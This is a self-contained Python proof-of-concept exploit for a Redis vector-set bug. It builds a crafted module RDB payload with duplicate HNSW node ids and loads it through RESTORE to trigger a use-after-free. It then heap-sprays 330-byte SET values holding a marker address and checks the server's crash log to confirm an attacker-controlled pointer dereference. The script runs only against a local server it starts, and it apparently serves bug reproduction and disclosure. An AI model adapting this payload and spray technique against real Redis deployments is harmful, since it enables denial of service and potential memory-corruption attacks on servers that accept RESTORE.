#!/usr/bin/env python3
"""Self-contained PoC for redis/redis#15385 (duplicate HNSW ids -> UAF).

Usage: python3 poc_15385.py /path/to/redis-server
Exit 0 = attacker-controlled dereference reproduced.
"""
import socket, struct, subprocess, sys, tempfile, time
from pathlib import Path

RDB_VERSION = 14
NODE_VALUE_OFF = 288
SDS_HDR = 5                      # 330-byte value -> sdshdr16, 5-byte header
MARKER = 0x00004D41524B4552      # canonical, unmapped ("MARKER")


def enc_len(v):
    if v < 1 << 6:
        return bytes([v])
    if v < 1 << 14:
        return bytes([0x40 | (v >> 8), v & 0xFF])
    if v <= 0xFFFFFFFF:
        return b"\x80" + struct.pack("!I", v)
    return b"\x81" + struct.pack("!Q", v)


def dec_len(buf, pos):
    b = buf[pos]; pos += 1
    typ = (b & 0xC0) >> 6
    if typ == 0:
        return b & 0x3F, pos
    if typ == 1:
        return ((b & 0x3F) << 8) | buf[pos], pos + 1
    return struct.unpack("!Q" if b == 0x81 else "!I", buf[pos:pos + (8 if b == 0x81 else 4)])[0], pos + (8 if b == 0x81 else 4)


def encode(*args):
    out = b"*%d\r\n" % len(args)
    for a in args:
        a = a.encode() if isinstance(a, str) else a
        out += b"$%d\r\n" % len(a) + a + b"\r\n"
    return out


def cmd(port, *args, timeout=5.0):
    with socket.create_connection(("127.0.0.1", port), timeout=timeout) as s:
        s.settimeout(timeout)
        s.sendall(encode(*args))
        return s.recv(1 << 20)


def m_uint(v):
    return enc_len(2) + enc_len(v)


def ser_node(name, node_id, links, m=16):
    params = [node_id, (1 << 24), len(links), m * 2, *links, 0, 0x3F800000]
    out = enc_len(5) + enc_len(len(name)) + name.encode()
    out += enc_len(5) + enc_len(8) + struct.pack("<ff", 1.0, 0.0)
    out += m_uint(len(params))
    for p in params:
        out += m_uint(p)
    return out


def build_payload(module_id, dupe):
    body = bytearray([7]) + enc_len(module_id)      # RDB_TYPE_MODULE_2
    body += m_uint(2) + m_uint(3) + m_uint(16 << 8) + m_uint(0)
    body += ser_node("a", 1, [2])
    body += ser_node("b", 1 if dupe else 3, [])
    body += ser_node("c", 2, [1] if dupe else [3])
    body += enc_len(0) + struct.pack("<H", RDB_VERSION) + b"\x00" * 8
    return bytes(body)


def fake_value(length, marker):
    pat = struct.pack("<Q", marker)
    pad = NODE_VALUE_OFF - SDS_HDR                    # 283
    return b"\x00" * pad + (pat * (length // 8 + 2))[:length - pad]


def main():
    binary = str(Path(sys.argv[1]).resolve())
    work = Path(tempfile.mkdtemp(prefix="vset_dupid_"))
    log = work / "redis.log"
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0)); port = s.getsockname()[1]
    proc = subprocess.Popen([binary, "--port", str(port), "--bind", "127.0.0.1",
                             "--protected-mode", "no", "--save", "", "--appendonly", "no",
                             "--dir", str(work), "--logfile", str(log)])
    for _ in range(400):
        try:
            if cmd(port, "PING", timeout=0.3) == b"+PONG\r\n":
                break
        except Exception:
            time.sleep(0.03)
    cmd(port, "VADD", "seed", "VALUES", "2", "1", "0", "seed", "NOQUANT", "M", "16")
    dump = cmd(port, "DUMP", "seed")
    module_id, _ = dec_len(dump[dump.index(b"\r\n") + 2:], 1)

    print("[1] control  ->", cmd(port, "RESTORE", "ctl", "0", build_payload(module_id, False), "REPLACE"))
    print("[2] exploit  ->", cmd(port, "RESTORE", "bad", "0", build_payload(module_id, True), "REPLACE"))
    print("[3] VLINKS a ->", cmd(port, "VLINKS", "bad", "a"))
    print("[4] VREM c   ->", cmd(port, "VREM", "bad", "c"))
    img = fake_value(330, MARKER)
    for i in range(600):
        cmd(port, "SET", "spray:%d" % i, img)
    try:
        print("[5] VLINKS a ->", cmd(port, "VLINKS", "bad", "a", timeout=4))
    except Exception as exc:
        print("[5] VLINKS a -> died (%s)" % type(exc).__name__)
    time.sleep(0.8)
    report = log.read_text(errors="replace")
    addr = rax = None
    for line in report.splitlines():
        if "Accessing address" in line:
            addr = int(line.split(":")[-1].strip(), 16)
        if line.startswith("RAX:"):
            rax = int(line.split()[0].split(":")[1], 16)
    print("[6] addr=%s rax=%s" % (hex(addr) if addr else None, hex(rax) if rax else None))
    ok = addr == MARKER or rax == MARKER
    print("[+] attacker-controlled pointer dereference confirmed" if ok else "[-] not reproduced")
    proc.kill()
    return 0 if ok else 1


if __name__ == "__main__":
    raise SystemExit(main())
